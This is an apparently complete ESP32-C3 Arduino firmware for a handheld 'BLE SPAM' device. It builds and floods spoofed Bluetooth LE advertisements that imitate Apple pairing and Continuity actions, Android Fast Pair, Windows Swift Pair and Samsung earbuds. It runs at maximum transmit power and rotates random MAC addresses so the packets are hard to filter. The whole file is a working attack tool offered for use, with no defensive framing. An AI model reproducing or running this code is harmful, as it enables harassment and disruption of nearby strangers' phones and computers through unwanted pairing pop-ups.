#include <Arduino.h>
#include <Wire.h>
#include <U8g2lib.h>
#include <Preferences.h>
#include <esp_mac.h>
#include <esp_system.h>
#include <esp_bt.h>
#include <esp_bt_main.h>
#include <esp_gap_ble_api.h>

// ============================================================================
// Pin Hardware (ESP32-C3)
// ============================================================================
static constexpr int PIN_BTN_DOWN    = 0;
static constexpr int PIN_BTN_CONFIRM = 1;
static constexpr int PIN_BTN_UP      = 2;
static constexpr int PIN_OLED_SDA    = 8;
static constexpr int PIN_OLED_SCL    = 9;

// Ganti ke U8G2_SSD1306_128X32_UNIVISION_F_HW_I2C jika pakai OLED 0.91"
U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2(U8G2_R0, U8X8_PIN_NONE);

// ============================================================================
// Tipe
// ============================================================================
enum ButtonEvent { BTN_NONE = 0, BTN_UP, BTN_DOWN, BTN_CONFIRM, BTN_BACK };

enum BleSpamAttackType {
    BLE_SPAM_ATTACK_APPLE_PAIRING,
    BLE_SPAM_ATTACK_APPLE_ACTION,
    BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE,
    BLE_SPAM_ATTACK_ANDROID_ALERT,
    BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR,
    BLE_SPAM_ATTACK_SAMSUNG,
    BLE_SPAM_ATTACK_BLE_BEACON,
    BLE_SPAM_ATTACK_RANDOM_ALL
};

enum BleSpamTxPower { BLE_SPAM_TX_MAX, BLE_SPAM_TX_HIGH, BLE_SPAM_TX_MEDIUM, BLE_SPAM_TX_LOW };

enum BleSpamMacRandMode {
    BLE_SPAM_MAC_OFF, BLE_SPAM_MAC_EVERY_1, BLE_SPAM_MAC_EVERY_2, BLE_SPAM_MAC_EVERY_3,
    BLE_SPAM_MAC_EVERY_5, BLE_SPAM_MAC_EVERY_10, BLE_SPAM_MAC_EVERY_25, BLE_SPAM_MAC_EVERY_50
};

struct BleSpamConfig {
    uint32_t adv_ms = 20;
    uint32_t gap_ms = 5;
    BleSpamTxPower tx_power = BLE_SPAM_TX_MAX;
    BleSpamMacRandMode mac_rand_mode = BLE_SPAM_MAC_EVERY_1;
};

struct BleSpamSelection {
    BleSpamAttackType attack_type = BLE_SPAM_ATTACK_ANDROID_ALERT;
    int device_index = 0;
};

struct DebouncedBtn {
    int pin;
    bool lastRaw = HIGH;
    bool stableState = HIGH;
    uint32_t lastChangeMs = 0;
    uint32_t pressStartMs = 0;
    bool longFired = false;
};

struct AppleProximityDevice { const char *name; uint16_t device_id; };
struct BleSpamAttackOption { BleSpamAttackType type; const char *label; };

// ============================================================================
// Data Payload
// ============================================================================
static const AppleProximityDevice APPLE_PROXIMITY_DEVICES[] = {
    {"AirPods Pro", 0x0E20}, {"AirPods Pro 2", 0x1420}, {"AirPods 4 ANC", 0x2820},
    {"AirPods 4", 0x2920}, {"AirPods Max", 0x0A20}, {"AirTag", 0x0055},
    {"Beats Fit Pro", 0x1220}, {"Beats Solo 4", 0x2520}
};
static constexpr int APPLE_PROXIMITY_COUNT =
    sizeof(APPLE_PROXIMITY_DEVICES) / sizeof(APPLE_PROXIMITY_DEVICES[0]);

static const uint8_t continuity_na_actions[] = {
    0x13, 0x24, 0x05, 0x27, 0x20, 0x19, 0x1E, 0x09, 0x2F, 0x02
};
static constexpr int continuity_na_count =
    sizeof(continuity_na_actions) / sizeof(continuity_na_actions[0]);

static const uint32_t android_models[] = {
    0x0001F0, 0x000047, 0x00000A, 0x00000B, 0x00000D, 0x000007, 0x000009, 0x000048,
    0xF00000, 0xF00001, 0xF00002, 0x0577B1, 0x05A9BC, 0x0602F0, 0x0603F0, 0x0744B6
};
static constexpr int android_models_count = sizeof(android_models) / sizeof(android_models[0]);

static const char *WINDOWS_PRESETS[] = {
    "Generic Swift Pair", "Never Gonna Give You Up", "Bill Nye's iPhone", "Skibidi Toilet", "FBI Van"
};
static constexpr int WINDOWS_PRESETS_COUNT = sizeof(WINDOWS_PRESETS) / sizeof(WINDOWS_PRESETS[0]);

static const uint32_t samsung_buds_models[] = {
    0xEE7A0C, 0x9D1700, 0x39EA48, 0xA7C62C, 0x850116, 0x3D8F41, 0x3B6D02, 0xAE063C
};
static constexpr int samsung_buds_count = sizeof(samsung_buds_models) / sizeof(samsung_buds_models[0]);

static const BleSpamAttackOption ATTACK_OPTIONS[] = {
    {BLE_SPAM_ATTACK_APPLE_PAIRING,         "Apple Pairing"},
    {BLE_SPAM_ATTACK_APPLE_ACTION,          "Apple Action"},
    {BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE, "Apple NotYours"},
    {BLE_SPAM_ATTACK_ANDROID_ALERT,         "Android FastPair"},
    {BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR,    "Windows Swift"},
    {BLE_SPAM_ATTACK_SAMSUNG,               "Samsung Spam"},
    {BLE_SPAM_ATTACK_BLE_BEACON,            "BLE Beacon"},
    {BLE_SPAM_ATTACK_RANDOM_ALL,            "Random / All"}
};
static constexpr int ATTACK_OPTION_COUNT = sizeof(ATTACK_OPTIONS) / sizeof(ATTACK_OPTIONS[0]);

// ============================================================================
// State
// ============================================================================
static DebouncedBtn btnUp{PIN_BTN_UP};
static DebouncedBtn btnDown{PIN_BTN_DOWN};
static DebouncedBtn btnConfirm{PIN_BTN_CONFIRM};

static BleSpamConfig gCfg;
static uint64_t rngState = 0;

static uint8_t  pktBuf[31];
static size_t   pktLen = 0;
static BleSpamAttackType gCurType = BLE_SPAM_ATTACK_ANDROID_ALERT;
static int      gCurDev = 0;

static esp_ble_adv_params_t advParams;

enum TxState { TX_IDLE, TX_STOP_MAC, TX_STOP, TX_CFG, TX_START, TX_ONAIR };
static volatile TxState txState = TX_IDLE;
static volatile bool sAdvRunning = false;
static volatile bool sStopEndsCycle = false;

static uint64_t nextRand64() {
    if (rngState == 0) {
        rngState = ((uint64_t)esp_random() << 32) ^ esp_random();
        if (rngState == 0) rngState = 0x9E3779B97F4A7C15ULL;
    }
    uint64_t x = rngState;
    x ^= x >> 12; x ^= x << 25; x ^= x >> 27;
    rngState = x;
    return x * 0x2545F4914F6CDD1DULL;
}

static void fastRandomMac(uint8_t mac[6]) {
    uint64_t r1 = nextRand64();
    uint64_t r2 = nextRand64();
    mac[0] = ((uint8_t)(r1 & 0xFE)) | 0x02;
    mac[1] = (uint8_t)(r1 >> 8);
    mac[2] = (uint8_t)(r1 >> 16);
    mac[3] = (uint8_t)(r1 >> 24);
    mac[4] = (uint8_t)(r2 & 0xFF);
    mac[5] = (uint8_t)(r2 >> 8);
}

static const char *txLabel(BleSpamTxPower p) {
    switch (p) {
        case BLE_SPAM_TX_MAX: return "MAX";
        case BLE_SPAM_TX_HIGH: return "HIGH";
        case BLE_SPAM_TX_MEDIUM: return "MED";
        default: return "LOW";
    }
}

static esp_power_level_t txToEspLevel(BleSpamTxPower p) {
    switch (p) {
        case BLE_SPAM_TX_MAX: return ESP_PWR_LVL_P21;
        case BLE_SPAM_TX_HIGH: return ESP_PWR_LVL_P9;
        case BLE_SPAM_TX_MEDIUM: return ESP_PWR_LVL_P6;
        default: return ESP_PWR_LVL_P3;
    }
}

static const char *macLabel(BleSpamMacRandMode m) {
    static const char *labels[] = {"OFF", "1 pkt", "2 pkt", "3 pkt", "5 pkt", "10 pkt", "25 pkt", "50 pkt"};
    return labels[(int)m % 8];
}

static uint32_t macDivisor(BleSpamMacRandMode m) {
    static const uint32_t divs[] = {0, 1, 2, 3, 5, 10, 25, 50};
    return divs[(int)m % 8];
}

// ============================================================================
// Tombol
// ============================================================================
static void initButtons() {
    pinMode(PIN_BTN_UP, INPUT_PULLUP);
    pinMode(PIN_BTN_DOWN, INPUT_PULLUP);
    pinMode(PIN_BTN_CONFIRM, INPUT_PULLUP);
}

static ButtonEvent pollButtons() {
    uint32_t now = millis();
    static constexpr uint32_t DEBOUNCE_MS = 25;
    static constexpr uint32_t LONG_BACK_MS = 600;

    auto readNav = [&](DebouncedBtn &b, ButtonEvent ev) -> ButtonEvent {
        bool raw = digitalRead(b.pin);
        if (raw != b.lastRaw) { b.lastRaw = raw; b.lastChangeMs = now; }
        if ((now - b.lastChangeMs) >= DEBOUNCE_MS && raw != b.stableState) {
            b.stableState = raw;
            if (b.stableState == LOW) return ev;
        }
        return BTN_NONE;
    };

    ButtonEvent e = readNav(btnUp, BTN_UP);
    if (e != BTN_NONE) return e;
    e = readNav(btnDown, BTN_DOWN);
    if (e != BTN_NONE) return e;

    bool rawC = digitalRead(btnConfirm.pin);
    if (rawC != btnConfirm.lastRaw) { btnConfirm.lastRaw = rawC; btnConfirm.lastChangeMs = now; }
    if ((now - btnConfirm.lastChangeMs) >= DEBOUNCE_MS && rawC != btnConfirm.stableState) {
        btnConfirm.stableState = rawC;
        if (btnConfirm.stableState == LOW) {
            btnConfirm.pressStartMs = now;
            btnConfirm.longFired = false;
        } else if (!btnConfirm.longFired) {
            return BTN_CONFIRM;
        }
    }
    if (btnConfirm.stableState == LOW && !btnConfirm.longFired &&
        (now - btnConfirm.pressStartMs) >= LONG_BACK_MS) {
        btnConfirm.longFired = true;
        return BTN_BACK;
    }
    return BTN_NONE;
}

// ============================================================================
// Preferences
// ============================================================================
static BleSpamConfig loadConfig() {
    BleSpamConfig c;
    Preferences prefs;
    if (prefs.begin("ble_spam", true)) {
        c.adv_ms = constrain(prefs.getUInt("adv_ms", 20), 5, 2000);
        c.gap_ms = constrain(prefs.getUInt("gap_ms", 5), 0, 2000);
        c.tx_power = (BleSpamTxPower)constrain(prefs.getUChar("tx", BLE_SPAM_TX_MAX), 0, 3);
        c.mac_rand_mode = (BleSpamMacRandMode)constrain(prefs.getUChar("mac", BLE_SPAM_MAC_EVERY_1), 0, 7);
        prefs.end();
    }
    return c;
}

static void saveConfig(const BleSpamConfig &c) {
    Preferences prefs;
    if (prefs.begin("ble_spam", false)) {
        prefs.putUInt("adv_ms", c.adv_ms);
        prefs.putUInt("gap_ms", c.gap_ms);
        prefs.putUChar("tx", (uint8_t)c.tx_power);
        prefs.putUChar("mac", (uint8_t)c.mac_rand_mode);
        prefs.end();
    }
}

// ============================================================================
// BLE mentah (Bluedroid GAP)
// ============================================================================
static void applyRandomAddr() {
    uint8_t mac[6];
    fastRandomMac(mac);
    mac[5] |= 0xC0;                       // paksa jadi random static address
    esp_ble_gap_set_rand_addr(mac);
}

static size_t buildPayload() {
    uint8_t *p = pktBuf;
    size_t i = 0;
    BleSpamAttackType type = gCurType;
    int devIdx = gCurDev;

    if (type == BLE_SPAM_ATTACK_RANDOM_ALL) {
        static const BleSpamAttackType picks[] = {
            BLE_SPAM_ATTACK_APPLE_PAIRING, BLE_SPAM_ATTACK_APPLE_ACTION,
            BLE_SPAM_ATTACK_ANDROID_ALERT, BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR,
            BLE_SPAM_ATTACK_SAMSUNG
        };
        type = picks[esp_random() % 5];
        devIdx = 0;
    }

    switch (type) {
        case BLE_SPAM_ATTACK_APPLE_PAIRING:
        case BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE: {
            uint16_t devId = (devIdx >= 0 && devIdx < APPLE_PROXIMITY_COUNT)
                ? APPLE_PROXIMITY_DEVICES[devIdx].device_id
                : APPLE_PROXIMITY_DEVICES[esp_random() % APPLE_PROXIMITY_COUNT].device_id;
            p[i++] = 0x1E; p[i++] = 0xFF; p[i++] = 0x4C; p[i++] = 0x00;
            p[i++] = 0x07; p[i++] = 0x19;
            p[i++] = (type == BLE_SPAM_ATTACK_APPLE_PAIRING) ? 0x07 : 0x01;
            p[i++] = (uint8_t)(devId >> 8); p[i++] = (uint8_t)(devId & 0xFF);
            p[i++] = 0x55;
            esp_fill_random(p + i, 3); i += 3;
            p[i++] = 0x00; p[i++] = 0x00;
            esp_fill_random(p + i, 16); i += 16;
            break;                                    // 31 byte, tanpa flags
        }
        case BLE_SPAM_ATTACK_APPLE_ACTION: {
            p[i++] = 0x02; p[i++] = 0x01; p[i++] = 0x06;
            p[i++] = 0x0A; p[i++] = 0xFF; p[i++] = 0x4C; p[i++] = 0x00;
            p[i++] = 0x0F; p[i++] = 0x05;
            p[i++] = 0xC1;
            p[i++] = continuity_na_actions[esp_random() % continuity_na_count];
            esp_fill_random(p + i, 3); i += 3;
            break;
        }
        case BLE_SPAM_ATTACK_ANDROID_ALERT: {
            p[i++] = 0x02; p[i++] = 0x01; p[i++] = 0x06;   // flags
            uint32_t model = android_models[esp_random() % android_models_count];
            p[i++] = 0x06; p[i++] = 0x16;                   // svc data 16-bit
            p[i++] = 0x2C; p[i++] = 0xFE;                   // 0xFE2C (little endian)
            p[i++] = (uint8_t)(model >> 16);
            p[i++] = (uint8_t)(model >> 8);
            p[i++] = (uint8_t)model;
            break;
        }
        case BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR: {
            const char *name = (devIdx >= 0 && devIdx < WINDOWS_PRESETS_COUNT)
                ? WINDOWS_PRESETS[devIdx] : WINDOWS_PRESETS[0];
            size_t nLen = min(strlen(name), (size_t)20);
            p[i++] = 0x02; p[i++] = 0x01; p[i++] = 0x06;
            p[i++] = (uint8_t)(6 + nLen); p[i++] = 0xFF;
            p[i++] = 0x06; p[i++] = 0x00;
            p[i++] = 0x03; p[i++] = 0x00; p[i++] = 0x80;
            memcpy(p + i, name, nLen); i += nLen;
            break;
        }
        case BLE_SPAM_ATTACK_SAMSUNG: {
            p[i++] = 0x02; p[i++] = 0x01; p[i++] = 0x06;
            uint32_t model = samsung_buds_models[esp_random() % samsung_buds_count];
            p[i++] = 0x09; p[i++] = 0xFF;
            p[i++] = 0x75; p[i++] = 0x00;
            p[i++] = 0x42; p[i++] = 0x09; p[i++] = 0x81;
            p[i++] = (uint8_t)(model >> 16);
            p[i++] = (uint8_t)(model >> 8);
            p[i++] = (uint8_t)model;
            break;
        }
        case BLE_SPAM_ATTACK_BLE_BEACON: {
            p[i++] = 0x02; p[i++] = 0x01; p[i++] = 0x06;
            p[i++] = 0x09; p[i++] = 0x09;
            memcpy(p + i, "C3Beacon", 8); i += 8;
            break;
        }
        default: break;
    }
    pktLen = i;
    return i;
}

static void gapCallback(esp_gap_ble_cb_event_t event, esp_ble_gap_cb_param_t *param) {
    switch (event) {
        case ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT:
            if (txState == TX_CFG) {
                txState = TX_START;
                if (esp_ble_gap_start_advertising(&advParams) != ESP_OK) {
                    txState = TX_IDLE;
                }
            }
            break;

        case ESP_GAP_BLE_ADV_START_COMPLETE_EVT:
            if (param->adv_start_cmpl.status == ESP_BT_STATUS_SUCCESS) {
                sAdvRunning = true;
                txState = TX_ONAIR;
            } else {
                sAdvRunning = false;
                txState = TX_IDLE;
            }
            break;

        case ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT: {
            sAdvRunning = false;
            bool endCycle = sStopEndsCycle;
            sStopEndsCycle = false;
            if (endCycle) {
                txState = TX_IDLE;
            } else {
                if (txState == TX_STOP_MAC) applyRandomAddr();
                buildPayload();
                txState = TX_CFG;
                if (esp_ble_gap_config_adv_data_raw(pktBuf, pktLen) != ESP_OK) txState = TX_IDLE;
            }
            break;
        }
        default: break;
    }
}

static bool bleBegin() {
    esp_bt_controller_mem_release(ESP_BT_MODE_CLASSIC_BT);

    esp_bt_controller_config_t btCfg = BT_CONTROLLER_INIT_CONFIG_DEFAULT();
    if (esp_bt_controller_init(&btCfg) != ESP_OK) return false;
    if (esp_bt_controller_enable(ESP_BT_MODE_BLE) != ESP_OK) return false;
    if (esp_bluedroid_init() != ESP_OK) return false;
    if (esp_bluedroid_enable() != ESP_OK) return false;

    esp_ble_gap_register_callback(gapCallback);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, txToEspLevel(gCfg.tx_power));

    memset(&advParams, 0, sizeof(advParams));
    advParams.adv_int_min       = 0x20;                 // 20 ms
    advParams.adv_int_max       = 0x20;
    advParams.adv_type          = ADV_TYPE_IND;         // connectable + scannable
    advParams.own_addr_type     = BLE_ADDR_TYPE_RANDOM;
    advParams.channel_map       = ADV_CHNL_ALL;
    advParams.adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY;

    txState = TX_IDLE;
    sAdvRunning = false;
    sStopEndsCycle = false;
    return true;
}

static void bleEnd() {
    if (sAdvRunning) esp_ble_gap_stop_advertising();
    delay(50);
    esp_bluedroid_disable();
    esp_bluedroid_deinit();
    esp_bt_controller_disable();
    esp_bt_controller_deinit();
    sAdvRunning = false;
    txState = TX_IDLE;
}

// ============================================================================
// UI OLED
// ============================================================================
static int menuLoop(const char *title, int count, const char *(*labelAt)(int)) {
    int cursor = 0, scroll = 0;
    bool dirty = true;
    while (true) {
        if (dirty) {
            if (cursor < scroll) scroll = cursor;
            if (cursor >= scroll + 4) scroll = cursor - 3;
            u8g2.clearBuffer();
            u8g2.setFont(u8g2_font_6x10_tf);
            u8g2.drawStr(0, 10, title);
            u8g2.drawHLine(0, 12, 128);
            for (int r = 0; r < 4 && (scroll + r) < count; r++) {
                int idx = scroll + r;
                int y = 24 + r * 10;
                if (idx == cursor) {
                    u8g2.drawBox(0, y - 9, 128, 10);
                    u8g2.setDrawColor(0);
                    u8g2.drawStr(2, y, labelAt(idx));
                    u8g2.setDrawColor(1);
                } else {
                    u8g2.drawStr(2, y, labelAt(idx));
                }
            }
            u8g2.drawStr(0, 64, "UP/DN  OK  HOLD=Back");
            u8g2.sendBuffer();
            dirty = false;
        }
        ButtonEvent ev = pollButtons();
        if (ev == BTN_UP) { cursor = (cursor + count - 1) % count; dirty = true; }
        else if (ev == BTN_DOWN) { cursor = (cursor + 1) % count; dirty = true; }
        else if (ev == BTN_CONFIRM) return cursor;
        else if (ev == BTN_BACK) return -1;
        delay(5);
    }
}

static const char *attackLabelAt(int idx) { return ATTACK_OPTIONS[idx].label; }

static int getDeviceCount(BleSpamAttackType t) {
    if (t == BLE_SPAM_ATTACK_APPLE_PAIRING || t == BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE)
        return APPLE_PROXIMITY_COUNT + 1;
    if (t == BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR) return WINDOWS_PRESETS_COUNT;
    return 2;
}

static const char *deviceLabelAt(int idx) {
    if (gCurType == BLE_SPAM_ATTACK_APPLE_PAIRING || gCurType == BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE)
        return (idx < APPLE_PROXIMITY_COUNT) ? APPLE_PROXIMITY_DEVICES[idx].name : "Random / All";
    if (gCurType == BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR)
        return WINDOWS_PRESETS[idx];
    return (idx == 0) ? "Default" : "Random";
}

static bool configScreen(const BleSpamSelection &sel) {
    int cursor = 0;
    bool editing = false, dirty = true;
    while (true) {
        if (dirty) {
            u8g2.clearBuffer();
            u8g2.setFont(u8g2_font_6x10_tf);
            u8g2.drawStr(0, 10, "CFG");
            u8g2.drawStr(32, 10, ATTACK_OPTIONS[sel.attack_type].label);
            u8g2.drawHLine(0, 12, 128);

            char l[5][24];
            snprintf(l[0], sizeof(l[0]), "%cAdv: %lu ms", (cursor == 0) ? '>' : ' ', (unsigned long)gCfg.adv_ms);
            snprintf(l[1], sizeof(l[1]), "%cGap: %lu ms", (cursor == 1) ? '>' : ' ', (unsigned long)gCfg.gap_ms);
            snprintf(l[2], sizeof(l[2]), "%cTX:  %s", (cursor == 2) ? '>' : ' ', txLabel(gCfg.tx_power));
            snprintf(l[3], sizeof(l[3]), "%cMAC: %s", (cursor == 3) ? '>' : ' ', macLabel(gCfg.mac_rand_mode));
            snprintf(l[4], sizeof(l[4]), "%c[ START ]", (cursor == 4) ? '>' : ' ');

            for (int i = 0; i < 5; i++) {
                int y = 23 + i * 9;
                if (editing && cursor == i) u8g2.drawStr(114, y, "*");
                u8g2.drawStr(0, y, l[i]);
            }
            u8g2.sendBuffer();
            dirty = false;
        }
        ButtonEvent ev = pollButtons();
        if (ev == BTN_BACK) { if (editing) { editing = false; dirty = true; } else return false; }
        else if (ev == BTN_CONFIRM) { if (cursor == 4) { saveConfig(gCfg); return true; } editing = !editing; dirty = true; }
        else if (ev == BTN_UP || ev == BTN_DOWN) {
            int dir = (ev == BTN_UP) ? 1 : -1;
            if (!editing) cursor = (cursor + 5 + dir) % 5;
            else if (cursor == 0) gCfg.adv_ms = constrain((int32_t)gCfg.adv_ms + dir * 5, 5, 2000);
            else if (cursor == 1) gCfg.gap_ms = constrain((int32_t)gCfg.gap_ms + dir * 5, 0, 2000);
            else if (cursor == 2) gCfg.tx_power = (BleSpamTxPower)((((int)gCfg.tx_power + dir) % 4 + 4) % 4);
            else if (cursor == 3) gCfg.mac_rand_mode = (BleSpamMacRandMode)((((int)gCfg.mac_rand_mode + dir) % 8 + 8) % 8);
            dirty = true;
        }
        delay(5);
    }
}

static void runSpam(const BleSpamSelection &sel) {
    gCurType = sel.attack_type;
    gCurDev  = sel.device_index;

    if (!bleBegin()) {
        u8g2.clearBuffer();
        u8g2.setFont(u8g2_font_6x10_tf);
        u8g2.drawStr(0, 30, "BLE init FAILED");
        u8g2.sendBuffer();
        delay(1500);
        return;
    }

    uint32_t pktCounter = 0, sent = 0, winPkts = 0;
    uint32_t winStart = millis(), lastUi = 0, advStop = 0, nextSend = 0;
    bool macInit = false, blink = false;
    float pktPerSec = 0.0f;

    while (true) {
        uint32_t now = millis();
        if (pollButtons() == BTN_BACK) break;

        switch (txState) {
            case TX_IDLE:
                if ((int32_t)(now - nextSend) >= 0) {
                    uint32_t div = macDivisor(gCfg.mac_rand_mode);
                    bool newMac = (gCfg.mac_rand_mode != BLE_SPAM_MAC_OFF) &&
                                  (!macInit || (div > 0 && pktCounter % div == 0));
                    buildPayload();
                    pktCounter++;
                    if (sAdvRunning) {
                        sStopEndsCycle = false;
                        txState = newMac ? TX_STOP_MAC : TX_STOP;
                        esp_ble_gap_stop_advertising();
                    } else {
                        if (newMac || !macInit) { applyRandomAddr(); macInit = true; }
                        txState = TX_CFG;
                        if (esp_ble_gap_config_adv_data_raw(pktBuf, pktLen) != ESP_OK) txState = TX_IDLE;
                    }
                }
                break;

            case TX_ONAIR:
                if ((int32_t)(now - advStop) >= 0) {
                    sent++; winPkts++;
                    sStopEndsCycle = true;
                    txState = TX_STOP;
                    esp_ble_gap_stop_advertising();
                }
                break;

            default: break;
        }

        if (txState == TX_IDLE && sStopEndsCycle == false && nextSend == 0) {
            nextSend = millis() + 1;
        }

        if (now - winStart >= 500) { pktPerSec = winPkts / 0.5f; winPkts = 0; winStart = now; }

        if (now - lastUi >= 250) {
            blink = !blink;
            lastUi = now;
            u8g2.clearBuffer();
            u8g2.setFont(u8g2_font_6x10_tf);
            u8g2.drawStr(0, 10, ATTACK_OPTIONS[sel.attack_type].label);
            if (blink) u8g2.drawStr(120, 10, "*");
            u8g2.drawHLine(0, 12, 128);

            char b[32];
            snprintf(b, sizeof(b), "Sent: %lu", (unsigned long)sent); u8g2.drawStr(0, 26, b);
            snprintf(b, sizeof(b), "Rate: %.1f pkt/s", pktPerSec); u8g2.drawStr(0, 38, b);
            snprintf(b, sizeof(b), "TX:%s MAC:%s", txLabel(gCfg.tx_power), macLabel(gCfg.mac_rand_mode)); u8g2.drawStr(0, 50, b);
            u8g2.drawStr(0, 64, "HOLD Confirm = STOP");
            u8g2.sendBuffer();
        }
        delay(1);
    }
    bleEnd();
}

void setup() {
    Serial.begin(115200);
    initButtons();
    Wire.begin(PIN_OLED_SDA, PIN_OLED_SCL);
    u8g2.begin();
    gCfg = loadConfig();
}

void loop() {
    int atkIdx = menuLoop("BLE SPAM C3", ATTACK_OPTION_COUNT, attackLabelAt);
    if (atkIdx < 0) return;

    BleSpamSelection sel{ATTACK_OPTIONS[atkIdx].type, 0};
    if (sel.attack_type != BLE_SPAM_ATTACK_RANDOM_ALL) {
        gCurType = sel.attack_type;
        int devIdx = menuLoop(ATTACK_OPTIONS[atkIdx].label, getDeviceCount(sel.attack_type), deviceLabelAt);
        if (devIdx < 0) return;
        sel.device_index = devIdx;
    }
    if (configScreen(sel)) runSpam(sel);
}
